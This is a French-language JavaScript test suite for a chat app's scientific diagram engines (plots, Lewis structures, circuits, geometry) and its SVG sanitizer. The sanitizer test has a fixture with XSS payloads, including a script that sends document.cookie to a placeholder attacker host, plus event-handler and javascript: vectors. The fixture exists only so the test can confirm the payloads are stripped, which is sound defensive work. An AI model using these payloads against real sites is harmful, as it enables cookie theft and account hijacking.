import assert from "node:assert/strict";
import fs from "node:fs";
import { createRequire } from "node:module";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import katex from "katex";
import "katex/contrib/mhchem";
import ts from "typescript";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const frontendRoot = path.resolve(__dirname, "..");
const nodeRequire = createRequire(import.meta.url);

function loadTsModule(relPath) {
  const fullPath = path.join(frontendRoot, relPath);
  const src = fs.readFileSync(fullPath, "utf8");
  const { outputText } = ts.transpileModule(sourceWithRelativeClean(src), {
    compilerOptions: {
      module: ts.ModuleKind.CommonJS,
      target: ts.ScriptTarget.ES2022,
      esModuleInterop: true,
    },
  });
  const mod = { exports: {} };
  const fn = new Function("exports", "require", "module", outputText);
  fn(
    mod.exports,
    (id) => {
      if (id.startsWith("./") || id.startsWith("../")) {
        const base = path.join(path.dirname(relPath), id);
        const candidate = fs.existsSync(path.join(frontendRoot, `${base}.ts`)) ? `${base}.ts` : `${base}.tsx`;
        return loadTsModule(candidate);
      }
      return nodeRequire(id);
    },
    mod,
  );
  return mod.exports;
}

function sourceWithRelativeClean(src) {
  return src;
}

const registry = loadTsModule("lib/diagrams/diagram-registry.ts");
const mathEngine = loadTsModule("lib/diagrams/math-plot-engine.ts");
const lewisEngine = loadTsModule("lib/diagrams/lewis-engine.ts");
const circuitEngine = loadTsModule("lib/diagrams/circuit-engine.ts");
const geometryEngine = loadTsModule("lib/diagrams/geometry-engine.ts");
const svgSanitizer = loadTsModule("lib/diagrams/svg-diagram-sanitizer.ts");

test("diagramKindFromLang et diagramKindFromClass reconnaissent tous les blocs scientifiques", () => {
  assert.equal(registry.diagramKindFromLang("clair-lewis"), "lewis");
  assert.equal(registry.diagramKindFromLang("clair-molecule"), "molecule");
  assert.equal(registry.diagramKindFromLang("smiles"), "molecule");
  assert.equal(registry.diagramKindFromLang("clair-plot"), "plot");
  assert.equal(registry.diagramKindFromLang("clair-circuit"), "circuit");
  assert.equal(registry.diagramKindFromLang("circuit"), "circuit");
  assert.equal(registry.diagramKindFromLang("clair-geometry"), "geometry");
  assert.equal(registry.diagramKindFromLang("clair-geo"), "geometry");
  assert.equal(registry.diagramKindFromLang("mermaid"), "mermaid");
  assert.equal(registry.diagramKindFromLang("clair-svg"), "svg");
  assert.equal(registry.diagramKindFromLang("python"), null);

  assert.equal(registry.diagramKindFromClass("language-clair-lewis"), "lewis");
  assert.equal(registry.diagramKindFromClass("language-clair-circuit"), "circuit");
  assert.equal(registry.diagramKindFromClass("language-clair-geometry"), "geometry");
  assert.equal(registry.diagramKindFromClass("foo language-clair-plot bar"), "plot");
  assert.equal(registry.diagramKindFromClass("language-typescript"), null);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("clair-lewis"), true);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("clair-circuit"), true);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("clair-geometry"), true);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("mermaid"), true);
});

test("math-plot-engine évalue l'AST sans eval, gère -x^2, pi, ln et coupe 1/x aux discontinuités", () => {
  const fnNegSq = mathEngine.compileMathExpression("-x^2");
  assert.equal(fnNegSq(2), -4);
  assert.equal(fnNegSq(-3), -9);

  const fnTrig = mathEngine.compileMathExpression("2sin(pi/2) + cos(0)");
  assert.ok(Math.abs(fnTrig(0) - 3) < 1e-9);

  const fnImplicit = mathEngine.compileMathExpression("2x(x+1)");
  assert.equal(fnImplicit(3), 24);

  const fnAbs = mathEngine.compileMathExpression("|x - 5| + ln(e)");
  assert.ok(Math.abs(fnAbs(2) - 4) < 1e-9);

  // Rejet d'expression malveillante ou trop longue
  assert.throws(() => mathEngine.compileMathExpression("process.exit(1)"));
  assert.throws(() => mathEngine.compileMathExpression("window.alert(1)"));
  assert.throws(() => mathEngine.compileMathExpression("x+".repeat(250) + "1"));

  // Discontinuité 1/x sur [-4, 4] : au moins 2 sous-segments séparés sans traverser l'asymptote
  const specInv = mathEngine.parsePlotSpec(
    JSON.stringify({
      title: "Fonction inverse",
      domain: [-4, 4],
      range: [-5, 5],
      functions: [{ expr: "1/x", label: "1/x" }],
      asymptotes: [{ x: 0, label: "x = 0" }],
      shadedAreas: [{ expr: "1/x", from: 1, to: 3, label: "Aire" }],
    }),
  );
  const geom = mathEngine.buildPlotGeometry(specInv, 640, 380);
  assert.equal(geom.curves.length, 1);
  assert.ok(geom.curves[0].paths.length >= 2, "1/x doit être découpée en au moins 2 branches");
  assert.equal(geom.asymptotes.length, 1);
  assert.equal(geom.shadedAreas.length, 1);

  const probe = geom.evaluateAtX(2);
  assert.ok(Math.abs(probe[0].y - 0.5) < 1e-9);
});

test("lewis-engine place VSEPR, doublets non liants, lacunes et charges sans collision", () => {
  const h2o = lewisEngine.parseLewisSpec(
    JSON.stringify({
      title: "Eau",
      atoms: [
        { id: "O1", el: "O", lonePairs: 2 },
        { id: "H1", el: "H" },
        { id: "H2", el: "H" },
      ],
      bonds: [
        { from: "O1", to: "H1", order: 1 },
        { from: "O1", to: "H2", order: 1 },
      ],
    }),
  );
  const layoutH2O = lewisEngine.computeLewisLayout(h2o);
  assert.equal(layoutH2O.atoms.length, 3);
  const oxy = layoutH2O.atoms.find((a) => a.id === "O1");
  assert.equal(oxy.lonePairs.length, 2);

  // BF3 avec lacune électronique + NH4+ avec charge et liaisons Cram
  const bf3 = lewisEngine.parseLewisSpec(
    JSON.stringify({
      atoms: [
        { id: "B1", el: "B", vacancy: true },
        { id: "F1", el: "F", lonePairs: 3 },
        { id: "F2", el: "F", lonePairs: 3 },
        { id: "F3", el: "F", lonePairs: 3 },
      ],
      bonds: [
        { from: "B1", to: "F1", order: 1 },
        { from: "B1", to: "F2", order: 1, stereo: "wedge" },
        { from: "B1", to: "F3", order: 1, stereo: "dash" },
      ],
    }),
  );
  const layoutBf3 = lewisEngine.computeLewisLayout(bf3);
  assert.equal(layoutBf3.atoms[0].vacancies.length, 1);
  assert.equal(layoutBf3.bonds[1].stereo, "wedge");
  assert.equal(layoutBf3.bonds[2].stereo, "dash");

  const nh4 = lewisEngine.parseLewisSpec(
    JSON.stringify({
      overallCharge: 1,
      atoms: [
        { id: "N1", el: "N", charge: 1 },
        { id: "H1", el: "H" },
        { id: "H2", el: "H" },
        { id: "H3", el: "H" },
        { id: "H4", el: "H" },
      ],
      bonds: [
        { from: "N1", to: "H1" },
        { from: "N1", to: "H2" },
        { from: "N1", to: "H3" },
        { from: "N1", to: "H4" },
      ],
    }),
  );
  const layoutNh4 = lewisEngine.computeLewisLayout(nh4);
  assert.ok(layoutNh4.bracketBox);
  assert.equal(layoutNh4.atoms[0].formalCharge.label, "+");
});

test("svg-diagram-sanitizer neutralise tout vecteur XSS et préserve les schémas vectoriels", () => {
  const dirty = `
    <svg viewBox="0 0 400 200" onload="alert(1)">
      <defs>
        <marker id="arrow" markerWidth="10" markerHeight="10" refX="8" refY="3" orient="auto">
          <path d="M0,0 L8,3 L0,6 Z" fill="currentColor" />
        </marker>
      </defs>
      <script>fetch("https://evil.tld/?c="+document.cookie)</script>
      <foreignObject width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="alert(1)"/></body></foreignObject>
      <use href="https://evil.tld/payload.svg#x" />
      <rect x="10" y="10" width="80" height="40" style="fill:url(https://evil.tld/leak);stroke:black" onclick="alert(2)" />
      <line x1="90" y1="30" x2="220" y2="30" stroke="currentColor" marker-end="url(#arrow)" />
      <a href="javascript:alert(3)"><text x="120" y="25">Force F</text></a>
    </svg>
  `;
  const res = svgSanitizer.sanitizeSvgMarkup(dirty);
  assert.equal(res.ok, true);
  assert.doesNotMatch(res.svg, /<script/i);
  assert.doesNotMatch(res.svg, /foreignObject/i);
  assert.doesNotMatch(res.svg, /onload|onclick|onerror/i);
  assert.doesNotMatch(res.svg, /javascript:/i);
  assert.doesNotMatch(res.svg, /evil\.tld/i);
  assert.match(res.svg, /<marker\b/);
  assert.match(res.svg, /markerWidth="10"/);
  assert.match(res.svg, /marker-end="url\(#arrow\)"/);
  assert.match(res.svg, /<line\b/);
});

test("katex + mhchem rend les équations chimiques et ions sans erreur", () => {
  const html = katex.renderToString("\\ce{CH4 + 2O2 -> CO2 + 2H2O} \\quad \\ce{SO4^2-}", {
    throwOnError: true,
    strict: false,
  });
  assert.doesNotMatch(html, /katex-error/);
  assert.match(html, /CO/);
  assert.match(html, /SO/);
});

test("code-canvas exclut les blocs schémas scientifiques sans path explicite", () => {
  const canvasCode = fs.readFileSync(path.join(frontendRoot, "lib/code-canvas.ts"), "utf8");
  assert.match(canvasCode, /NON_CANVAS_DIAGRAM_LANGS\.has\(language\)/);
  assert.match(canvasCode, /from "\.\/diagrams\/diagram-registry"/);
});

test("invariants CSS/sécurité et câblage universel de ChatDiagramBlock sur toutes les surfaces", () => {
  const css = fs.readFileSync(path.join(frontendRoot, "components/diagrams/ChatDiagramBlock.module.css"), "utf8");
  assert.doesNotMatch(css, /#[0-9a-fA-F]{3,8}\b/);
  assert.doesNotMatch(css, /transition\s*:\s*all/i);
  assert.match(css, /prefers-reduced-motion:\s*reduce/);
  assert.match(css, /tabular-nums/);

  const diagFiles = [
    "lib/diagrams/diagram-registry.ts",
    "lib/diagrams/math-plot-engine.ts",
    "lib/diagrams/lewis-engine.ts",
    "lib/diagrams/circuit-engine.ts",
    "lib/diagrams/geometry-engine.ts",
    "lib/diagrams/variation-engine.ts",
    "lib/diagrams/graph-engine.ts",
    "lib/diagrams/geo3d-engine.ts",
    "lib/diagrams/mechanics-engine.ts",
    "lib/diagrams/optics-engine.ts",
    "lib/diagrams/stats-engine.ts",
    "lib/diagrams/interval-engine.ts",
    "lib/diagrams/svg-diagram-sanitizer.ts",
    "components/diagrams/ChatDiagramBlock.tsx",
    "components/diagrams/LewisDiagramView.tsx",
    "components/diagrams/MathPlotView.tsx",
    "components/diagrams/CircuitDiagramView.tsx",
    "components/diagrams/GeometryDiagramView.tsx",
    "components/diagrams/VariationTableView.tsx",
    "components/diagrams/GraphDiagramView.tsx",
    "components/diagrams/Geo3dDiagramView.tsx",
    "components/diagrams/MechanicsDiagramView.tsx",
    "components/diagrams/OpticsDiagramView.tsx",
    "components/diagrams/StatsDiagramView.tsx",
    "components/diagrams/IntervalDiagramView.tsx",
    "components/diagrams/MoleculeSmilesView.tsx",
    "components/diagrams/MermaidDiagramView.tsx",
    "components/diagrams/InlineSvgDiagramView.tsx",
  ];
  for (const rel of diagFiles) {
    const src = fs.readFileSync(path.join(frontendRoot, rel), "utf8");
    assert.doesNotMatch(src, /:\s*any\b/, `Type any interdit dans ${rel}`);
    assert.doesNotMatch(src, /\beval\s*\(|new\s+Function\s*\(/, `eval/Function interdit dans ${rel}`);
  }

  const surfaces = [
    "components/chat-app.tsx",
    "components/chat-focus-discussion-modal.tsx",
    "components/jarvis-hud-drawer.tsx",
    "components/math-markdown.tsx",
    "components/flashback/RichMarkdownMath.tsx",
    "components/arena-round-view.tsx",
    "components/arena-verdict-section.tsx",
    "components/deep-search-modal.tsx",
    "components/brain-live-blocks.tsx",
  ];
  for (const rel of surfaces) {
    const src = fs.readFileSync(path.join(frontendRoot, rel), "utf8");
    assert.match(src, /ChatDiagramBlock/, `ChatDiagramBlock doit être câblé dans ${rel}`);
  }

  const dispatcher = fs.readFileSync(path.join(frontendRoot, "lib/chat-studio-dispatcher.ts"), "utf8");
  assert.match(dispatcher, /command:\s*"illustration"/);
});

test("circuit-engine soude les nœuds, détecte les jonctions >= 3 et sépare flèches u/i et label", () => {
  const spec = circuitEngine.parseCircuitSpec(
    JSON.stringify({
      title: "Pont diviseur + condensateur",
      standard: "iec",
      nodes: {
        A: [0, 2],
        B: [0, 0],
        C: [2, 0],
        D: [4, 0],
        E: [4, 2],
        F: [2, 2],
      },
      components: [
        { type: "voltage_source", from: "A", to: "B", label: "E", voltageArrow: "E" },
        { type: "resistor", from: "B", to: "C", label: "R₁", currentArrow: "i₁" },
        { type: "resistor", from: "C", to: "D", label: "R₂", voltageArrow: "u₂" },
        { type: "capacitor", from: "C", to: "F", label: "C" },
        { type: "wire", from: "D", to: "E" },
        { type: "wire", from: "E", to: "F" },
        { type: "wire", from: "F", to: "A" },
      ],
      ground: "F",
    }),
  );
  const layout = circuitEngine.computeCircuitLayout(spec);
  assert.equal(layout.dipoles.length, 7);
  assert.equal(layout.monopoles.length, 1);
  // Les nœuds C (3 branches) et F (3 fils + masse) doivent avoir des points de jonction
  assert.ok(layout.junctions.length >= 2, "Doit détecter les nœuds de degré >= 3");

  const r1 = layout.dipoles[1];
  assert.ok(r1.currentArrow);
  assert.ok(r1.labelPos);
  const r2 = layout.dipoles[2];
  assert.ok(r2.voltageArrow);
  assert.ok(r2.labelPos);
  // Label et flèche de tension doivent être de part et d'autre du dipôle
  const distLabelVoltage = Math.hypot(
    r2.labelPos.x - r2.voltageArrow.labelPos.x,
    r2.labelPos.y - r2.voltageArrow.labelPos.y,
  );
  assert.ok(distLabelVoltage > 30, "Le label et u₂ ne doivent pas se superposer");
});

test("geometry-engine garde un ratio 1:1 exact et résout projeté orthogonal, milieu et cercle circonscrit", () => {
  const spec = geometryEngine.parseGeometrySpec(
    JSON.stringify({
      title: "Hauteur et cercle circonscrit",
      points: [
        { id: "A", x: 0, y: 0 },
        { id: "B", x: 6, y: 0 },
        { id: "C", x: 2, y: 3.5 },
        { id: "H", construct: { op: "project", point: "C", on: ["A", "B"] } },
        { id: "M", construct: { op: "midpoint", of: ["A", "B"] } },
      ],
      polygons: [{ points: ["A", "B", "C"], fill: true }],
      segments: [
        { from: "C", to: "H", dashed: true, label: "h" },
        { from: "A", to: "M", ticks: 1 },
        { from: "M", to: "B", ticks: 1 },
      ],
      circles: [{ circumcircle: ["A", "B", "C"], dashed: true }],
      rightAngles: [{ points: ["C", "H", "B"] }],
      angles: [{ points: ["C", "A", "B"], label: "α" }],
    }),
  );
  const layout = geometryEngine.computeGeometryLayout(spec, 540);
  const pt = (id) => layout.points.find((p) => p.id === id);
  const A = pt("A");
  const B = pt("B");
  const C = pt("C");
  const H = pt("H");
  const M = pt("M");
  assert.ok(A && B && C && H && M);

  // Vérifie orthogonalité stricte CH . AB == 0 dans le repère pixel 1:1
  const dot = (C.x - H.x) * (B.x - A.x) + (C.y - H.y) * (B.y - A.y);
  assert.ok(Math.abs(dot) < 1e-6, `CH doit être orthogonal à AB (dot=${dot})`);

  // Vérifie que M est au milieu exact de AB
  assert.ok(Math.abs(M.x - (A.x + B.x) / 2) < 1e-6);
  assert.ok(Math.abs(M.y - (A.y + B.y) / 2) < 1e-6);

  // Vérifie que le cercle circonscrit passe exactement par A, B et C (ratio 1:1 prouvé)
  const circle = layout.circles[0];
  assert.ok(circle);
  for (const vertex of [A, B, C]) {
    const dist = Math.hypot(vertex.x - circle.cx, vertex.y - circle.cy);
    assert.ok(Math.abs(dist - circle.r) < 1e-4, `Sommet ${vertex.id} hors cercle: ${dist} vs ${circle.r}`);
  }
  assert.equal(layout.rightAngles.length, 1);
  assert.equal(layout.angles.length, 1);
  assert.equal(layout.segments[1].tickMarks.length, 1);
});

test("6 nouveaux moteurs STEM (variation, graph, geo3d, mechanics, optics, stats) + registry", () => {
  for (const [lang, kind] of [
    ["clair-variation", "variation"],
    ["clair-graph", "graph"],
    ["clair-geo3d", "geo3d"],
    ["clair-mechanics", "mechanics"],
    ["clair-optics", "optics"],
    ["clair-stats", "stats"],
  ]) {
    assert.equal(registry.diagramKindFromLang(lang), kind);
    assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has(lang), true);
  }
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("clair-exercise"), true);

  const variationEngine = loadTsModule("lib/diagrams/variation-engine.ts");
  const varLayout = variationEngine.computeVariationLayout(
    variationEngine.parseVariationSpec(
      JSON.stringify({
        title: "f(x) = x³ - 3x",
        xValues: ["-∞", "-1", "1", "+∞"],
        rows: [
          { label: "f'(x)", type: "sign", values: ["+", "0", "-", "0", "+"] },
          {
            label: "f(x)",
            type: "variation",
            items: [
              { value: "-∞", pos: "bottom" },
              { value: "2", pos: "top" },
              { value: "-2", pos: "bottom" },
              { value: "+∞", pos: "top" },
            ],
          },
        ],
      }),
    ),
  );
  assert.equal(varLayout.arrows.length, 3);
  assert.equal(varLayout.arrows[0].rising, true);
  assert.equal(varLayout.arrows[1].rising, false);

  const avLayout = variationEngine.computeVariationLayout(
    variationEngine.parseVariationSpec(
      JSON.stringify({
        mode: "avancement",
        equation: "CH4 + 2 O2 -> CO2 + 2 H2O",
        species: ["CH₄", "2 O₂", "CO₂", "2 H₂O"],
        states: [
          { label: "Initial", x: "0", values: ["2", "4", "0", "0"] },
          { label: "Final", x: "x_max", values: ["0", "0", "2", "4"] },
        ],
      }),
    ),
  );
  assert.ok(avLayout.texts.some((t) => t.text.includes("CH4")));

  const graphEngine = loadTsModule("lib/diagrams/graph-engine.ts");
  const gLayout = graphEngine.computeGraphLayout(
    graphEngine.parseGraphSpec(
      JSON.stringify({
        title: "Arbre de probabilités",
        nodes: [{ id: "R", label: "Ω" }, { id: "A", label: "A" }, { id: "B", label: "Ā" }],
        edges: [
          { from: "R", to: "A", weight: "0,3" },
          { from: "R", to: "B", weight: "0,7" },
        ],
      }),
    ),
  );
  assert.equal(gLayout.nodes.length, 3);
  assert.equal(gLayout.edges.length, 2);

  const geo3dEngine = loadTsModule("lib/diagrams/geo3d-engine.ts");
  const g3dLayout = geo3dEngine.computeGeo3dLayout(
    geo3dEngine.parseGeo3dSpec(
      JSON.stringify({
        title: "Cube ABCDEFGH",
        solid: "cube",
        dimensions: [4, 4, 4],
        vectors: [{ from: "A", to: "G", label: "AG" }],
      }),
    ),
  );
  assert.equal(g3dLayout.points.length, 8);
  assert.equal(g3dLayout.edges.length, 12);
  assert.equal(g3dLayout.vectors.length, 1);

  const mechEngine = loadTsModule("lib/diagrams/mechanics-engine.ts");
  const mLayout = mechEngine.computeMechanicsLayout(
    mechEngine.parseMechanicsSpec(
      JSON.stringify({
        scene: "inclined_plane",
        angleDeg: 30,
        forces: [
          { label: "P", direction: "down", decompose: true },
          { label: "R_N", direction: "normal" },
        ],
      }),
    ),
  );
  assert.ok(mLayout.lines.length >= 6);

  const opticsEngine = loadTsModule("lib/diagrams/optics-engine.ts");
  const oLayout = opticsEngine.computeOpticsLayout(
    opticsEngine.parseOpticsSpec(
      JSON.stringify({ mode: "converging_lens", focalLength: 4, objectDistance: -8, objectHeight: 2 }),
    ),
  );
  assert.match(oLayout.summary, /OA' = 8\.00/);
  assert.match(oLayout.summary, /image réelle/);

  const statsEngine = loadTsModule("lib/diagrams/stats-engine.ts");
  const sLayout = statsEngine.computeStatsLayout(
    statsEngine.parseStatsSpec(
      JSON.stringify({ mode: "normal", mu: 0, sigma: 1, shadeFrom: -1, shadeTo: 1 }),
    ),
  );
  assert.match(sLayout.subtitle, /68\.3 %/);

  const intervalEngine = loadTsModule("lib/diagrams/interval-engine.ts");
  assert.equal(registry.diagramKindFromLang("clair-interval"), "interval");
  const iLayout = intervalEngine.computeIntervalLayout(
    intervalEngine.parseIntervalSpec(
      JSON.stringify({
        title: "Intervalles I et J",
        intervals: [
          { label: "I", min: -2, max: 2, minClosed: true, maxClosed: true },
          { label: "J", min: 0, max: 5, minClosed: true, maxClosed: false },
        ],
        showOperation: "both",
        showSetNotation: true,
      }),
    ),
  );
  assert.ok(iLayout.summaryLines.some((l) => l.includes("[-2 ; 2] = { x ∈ ℝ | -2 ≤ x ≤ 2 }")));
  assert.ok(iLayout.summaryLines.some((l) => l.includes("I ∩ J = [0 ; 2]")));
  assert.ok(iLayout.summaryLines.some((l) => l.includes("I ∪ J = [-2 ; 5[")));
});

test("clair-plot monotone cubic spline passes EXACTLY through all remarkable points", () => {
  const plotEngine = loadTsModule("lib/diagrams/math-plot-engine.ts");
  const pts = [
    [-4, -5],
    [-2, 2],
    [-1, 3.5],
    [0, 4],
    [1, 2],
    [2, 0],
    [3, -0.5],
    [4, 2],
    [5, 5.5],
  ];
  const fn = plotEngine.compileMonotoneSpline(pts);
  for (const [x, y] of pts) {
    assert.ok(Math.abs(fn(x) - y) < 1e-9, `Expected f(${x}) === ${y}, got ${fn(x)}`);
  }
  assert.ok(Number.isNaN(fn(-4.5)));
  assert.ok(Number.isNaN(fn(5.5)));

  const spec = plotEngine.parsePlotSpec(
    JSON.stringify({
      title: "Courbe représentative Cf sur [-4 ; 5]",
      domain: [-5, 6],
      functions: [{ label: "Cf", points: pts }],
      points: pts.map(([x, y], idx) => ({ x, y, label: `P${idx}` })),
    }),
  );
  const layout = plotEngine.buildPlotGeometry(spec);
  assert.equal(layout.curves.length, 1);
  assert.ok(layout.curves[0].paths.length >= 1);
  // Le cadrage vertical ne doit jamais couper les bornes d'une courbe bornée ([-5, 5.5])
  assert.ok(layout.yDomain[0] <= -5, `yMin ${layout.yDomain[0]} clipped -5`);
  assert.ok(layout.yDomain[1] >= 5.5, `yMax ${layout.yDomain[1]} clipped 5.5`);

  // Auto-routage clair-graph avec payload de courbe de fonction -> plot
  const registry = loadTsModule("lib/diagrams/diagram-registry.ts");
  assert.equal(
    registry.resolveEffectiveDiagramKind(
      "graph",
      JSON.stringify({ title: "Courbe Cf", domain: [-4, 5], functions: [{ label: "Cf", points: pts }] }),
    ),
    "plot",
  );
  assert.equal(
    registry.resolveEffectiveDiagramKind(
      "graph",
      JSON.stringify({ nodes: [{ id: "A" }, { id: "B" }], edges: [{ from: "A", to: "B" }] }),
    ),
    "graph",
  );
});

test("MermaidDiagramView force htmlLabels: false pour préserver les textes après sanitizeSvgMarkup", () => {
  const mermaidViewSrc = fs.readFileSync(
    path.join(frontendRoot, "components/diagrams/MermaidDiagramView.tsx"),
    "utf8",
  );
  assert.match(mermaidViewSrc, /htmlLabels:\s*false\b/);

  const mermaidSvg = `
    <svg id="clair_mmd_1" viewBox="0 0 420 140" xmlns="http://www.w3.org/2000/svg">
      <g class="node">
        <rect x="10" y="20" width="120" height="44" />
        <g class="label">
          <text x="70" y="42" text-anchor="middle">
            <tspan xml:space="preserve" dy="0">Eau + CO2</tspan>
          </text>
        </g>
      </g>
    </svg>
  `;
  const clean = svgSanitizer.sanitizeSvgMarkup(mermaidSvg);
  assert.equal(clean.ok, true);
  assert.match(clean.svg, /Eau \+ CO2/);
  assert.match(clean.svg, /xml:space="preserve"/);
});

test("clair-plot infers positive xDomain from spline points without clipping and parses axis label aliases", () => {
  const plotEngine = loadTsModule("lib/diagrams/math-plot-engine.ts");
  // Cas typique SVT/Physique sans `domain` explicite : points de t = 0 à t = 10 min
  const spec = plotEngine.parsePlotSpec(
    JSON.stringify({
      title: "Suivi de la concentration en dioxygène en fonction du temps",
      x_label: "Temps t (min)",
      yAxis: { label: "Concentration en O₂ (mg·L⁻¹)" },
      functions: [
        {
          label: "Enceinte 1 (Feuilles)",
          points: [
            [0, 4],
            [2, 5.2],
            [5, 6.5],
            [8, 5.3],
            [10, 4.5],
          ],
        },
        {
          label: "Enceinte 2 (Levures)",
          points: [
            [0, 8],
            [5, 5],
            [10, 2],
          ],
        },
      ],
      asymptotes: [{ x: 5, label: "Extinction lumière" }],
    }),
  );

  // Ne doit PAS retomber sur [-6, 6] qui laissait [-6, 0] vide et coupait t > 6
  assert.deepEqual(spec.xDomain, [0, 10]);
  assert.equal(spec.xLabel, "Temps t (min)");
  assert.equal(spec.yLabel, "Concentration en O₂ (mg·L⁻¹)");

  const geom = plotEngine.buildPlotGeometry(spec);
  assert.deepEqual(geom.xDomain, [0, 10]);
  assert.ok(geom.padLeft >= 68, "padLeft doit s'élargir pour accueillir yLabel sans chevauchement");
  assert.ok(geom.padBottom >= 52, "padBottom doit s'élargir pour accueillir xLabel");
  assert.equal(geom.asymptotes.length, 1);
  assert.equal(geom.asymptotes[0].label, "Extinction lumière");
  // Vérifie que t = 10 est bien évalué et non coupé à 6
  const at10 = geom.evaluateAtX(10);
  assert.ok(Math.abs(at10[0].y - 4.5) < 1e-6);
  assert.ok(Math.abs(at10[1].y - 2) < 1e-6);
});
